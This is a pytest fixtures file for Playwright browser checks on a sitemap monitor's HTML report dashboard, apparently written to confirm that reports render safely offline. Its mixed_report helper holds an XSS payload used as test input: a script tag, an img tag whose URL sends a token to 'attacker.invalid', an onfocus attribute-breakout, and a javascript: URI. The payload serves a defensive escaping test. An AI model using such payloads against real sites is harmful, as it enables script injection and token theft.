"""Fixtures for local, synthetic dashboard browser checks."""

from __future__ import annotations

from dataclasses import dataclass, field
from datetime import UTC, datetime
from pathlib import Path
from urllib.parse import urlsplit

import pytest
from playwright.sync_api import Browser, BrowserContext, Page, Route

from secure_sitemap_monitor.demo import create_demo_report
from secure_sitemap_monitor.freshness import MonitorStatus
from secure_sitemap_monitor.monitor import Diagnostic, TargetResult
from secure_sitemap_monitor.reporting.html_report import render_html
from secure_sitemap_monitor.reporting.json_report import render_json
from secure_sitemap_monitor.reporting.models import RunReport, build_report

REPORTS_DIR = Path("reports/browser").resolve()
SCREENSHOTS_DIR = REPORTS_DIR / "screenshots"
AXE_SCRIPT = Path(__file__).parent / "assets" / "axe.min.js"
FIXED_TIME = datetime(2025, 1, 2, 12, 0, tzinfo=UTC)


@dataclass
class BrowserObservations:
    browser_name: str
    browser_version: str
    console_errors: list[str] = field(default_factory=list)
    page_errors: list[str] = field(default_factory=list)
    failed_requests: list[str] = field(default_factory=list)
    http_attempts: list[str] = field(default_factory=list)
    dialogs: list[str] = field(default_factory=list)
    navigations: list[str] = field(default_factory=list)


@pytest.fixture
def observations(
    browser: Browser,
    context: BrowserContext,
    page: Page,
    record_property,
    request: pytest.FixtureRequest,
) -> BrowserObservations:
    """Collect page-originated errors and abort any HTTP(S) request before egress."""
    result = BrowserObservations(
        browser_name=browser.browser_type.name,
        browser_version=browser.version,
    )
    record_property("browser", result.browser_name)
    record_property("browser_version", result.browser_version)
    request.node._phase053_observations = result
    request.node._phase053_page = page

    def block_external(route: Route) -> None:
        scheme = urlsplit(route.request.url).scheme.lower()
        if scheme in {"http", "https"}:
            result.http_attempts.append(route.request.url)
            route.abort("blockedbyclient")
        else:
            route.continue_()

    context.route("**/*", block_external)
    page.on(
        "console",
        lambda message: (
            result.console_errors.append(message.text) if message.type == "error" else None
        ),
    )
    page.on("pageerror", lambda error: result.page_errors.append(str(error)))
    page.on("requestfailed", lambda request: result.failed_requests.append(request.url))
    page.on(
        "framenavigated",
        lambda frame: result.navigations.append(frame.url) if frame == page.main_frame else None,
    )

    def dismiss_dialog(dialog) -> None:
        result.dialogs.append(f"{dialog.type}: {dialog.message}")
        dialog.dismiss()

    page.on("dialog", dismiss_dialog)
    yield result
    assert result.console_errors == [], result.console_errors
    assert result.page_errors == [], result.page_errors
    assert result.failed_requests == [], result.failed_requests
    assert result.http_attempts == [], result.http_attempts
    assert result.dialogs == [], result.dialogs
    assert all(url.startswith("file:") for url in result.navigations), result.navigations


@pytest.fixture
def reports(tmp_path: Path):
    """Write HTML and JSON through the production report renderers."""

    def write(name: str, report: RunReport, *, max_diagnostics: int = 100) -> tuple[Path, Path]:
        html_path = tmp_path / f"{name}.html"
        json_path = tmp_path / f"{name}.json"
        html_path.write_text(render_html(report, max_diagnostics=max_diagnostics), encoding="utf-8")
        json_path.write_text(render_json(report), encoding="utf-8")
        return html_path, json_path

    return write


@pytest.fixture
def demo_report() -> RunReport:
    return create_demo_report()


@pytest.fixture
def mixed_report_factory():
    return mixed_report


@pytest.fixture
def empty_report_case() -> RunReport:
    return empty_report()


@pytest.fixture
def zero_url_report_case() -> RunReport:
    return zero_url_report()


def target_result(
    identifier: str,
    status: MonitorStatus,
    *,
    sitemap_documents: int = 1,
    request_attempts: int = 1,
    url_entries: int = 0,
    valid: int = 0,
    missing: int = 0,
    invalid: int = 0,
    future: int = 0,
    fresh: int = 0,
    stale: int = 0,
    duplicates: int = 0,
    partial: bool = False,
    diagnostics: tuple[Diagnostic, ...] = (),
) -> TargetResult:
    return TargetResult(
        target_id=identifier,
        started_at=FIXED_TIME,
        duration_seconds=0.125,
        status=status,
        sitemap_documents_processed=sitemap_documents,
        sitemap_documents_skipped=0,
        request_attempts=request_attempts,
        url_entries=url_entries,
        valid_timestamps=valid,
        missing_timestamps=missing,
        invalid_timestamps=invalid,
        future_timestamps=future,
        fresh_entries=fresh,
        stale_entries=stale,
        duplicate_entries=duplicates,
        newest_lastmod=FIXED_TIME if valid else None,
        oldest_lastmod=FIXED_TIME if valid else None,
        partial=partial,
        diagnostics=diagnostics,
    )


def mixed_report(
    *, diagnostic_count: int = 2, malicious: bool = False, long_diagnostic: bool = False
) -> RunReport:
    """Build synthetic engine results, then use the production report model."""
    attack = (
        "<script>window.__reportXss = 1</script> "
        '<img src="https://attacker.invalid/p?token=secret-canary" '
        'onerror="window.__reportXss = 2"> '
        '" autofocus onfocus="window.__reportXss = 3" '
        "javascript:window.__reportXss=4 \x1b"
        if malicious
        else ("Diagnostic-" + ("unbroken" * 120) if long_diagnostic else "Synthetic warning")
    )
    findings = tuple(
        Diagnostic("synthetic_failure", f"Finding {index:03d}: {attack}")
        for index in range(diagnostic_count)
    )
    long_name = "Long synthetic display name " + ("Northstar-" * 24)
    results = (
        target_result(
            "healthy", MonitorStatus.FRESH, url_entries=2, valid=2, fresh=2, duplicates=1
        ),
        target_result("warning", MonitorStatus.STALE, url_entries=3, stale=1, missing=1, invalid=1),
        target_result(
            "failed",
            MonitorStatus.FETCH_ERROR,
            sitemap_documents=0,
            partial=True,
            diagnostics=findings,
        ),
    )
    names = {
        "healthy": "Healthy synthetic target",
        "warning": long_name,
        "failed": "Failed target with Unicode: 東京 — Δοκιμή",
    }
    return build_report(
        results,
        names,
        started_at=FIXED_TIME,
        generated_at=FIXED_TIME,
        run_id="browser-phase053-synthetic",
        demonstration=True,
    )


def empty_report() -> RunReport:
    return build_report(
        (),
        {},
        started_at=FIXED_TIME,
        generated_at=FIXED_TIME,
        run_id="browser-phase053-empty",
        demonstration=True,
    )


def zero_url_report() -> RunReport:
    result = target_result("zero-url", MonitorStatus.FRESH, sitemap_documents=1)
    return build_report(
        (result,),
        {"zero-url": "No page entries"},
        started_at=FIXED_TIME,
        generated_at=FIXED_TIME,
        run_id="browser-phase053-zero-url",
        demonstration=True,
    )


@pytest.fixture
def matrix_info(browser: Browser, record_property) -> dict[str, str]:
    metadata = {"browser": browser.browser_type.name, "version": browser.version}
    record_property("browser", metadata["browser"])
    record_property("browser_version", metadata["version"])
    return metadata


@pytest.fixture
def browser_screenshot_dir() -> Path:
    SCREENSHOTS_DIR.mkdir(parents=True, exist_ok=True)
    return SCREENSHOTS_DIR


@pytest.fixture
def axe_script() -> Path:
    assert AXE_SCRIPT.is_file()
    return AXE_SCRIPT


def pytest_report_header(config):
    if config.getoption("--browser", default=None):
        return (
            "Browser checks open local file reports; all HTTP(S) requests are "
            "intercepted and aborted"
        )
    return None


def pytest_collection_modifyitems(items) -> None:
    browser_dir = Path(__file__).parent.resolve()
    for item in items:
        if Path(item.path).resolve().is_relative_to(browser_dir):
            item.add_marker(pytest.mark.browser)


@pytest.hookimpl(hookwrapper=True)
def pytest_runtest_makereport(item, call):
    outcome = yield
    report = outcome.get_result()
    if report.when == "call" and report.failed:
        observed = getattr(item, "_phase053_observations", None)
        page = getattr(item, "_phase053_page", None)
        if observed is not None:
            viewport = page.viewport_size if page is not None else None
            print(
                "BROWSER_FAILURE "
                f"test={item.nodeid} browser={observed.browser_name} "
                f"version={observed.browser_version} viewport={viewport} "
                f"console={observed.console_errors} page_errors={observed.page_errors} "
                f"failed_requests={observed.failed_requests} "
                f"http_attempts={observed.http_attempts}"
            )
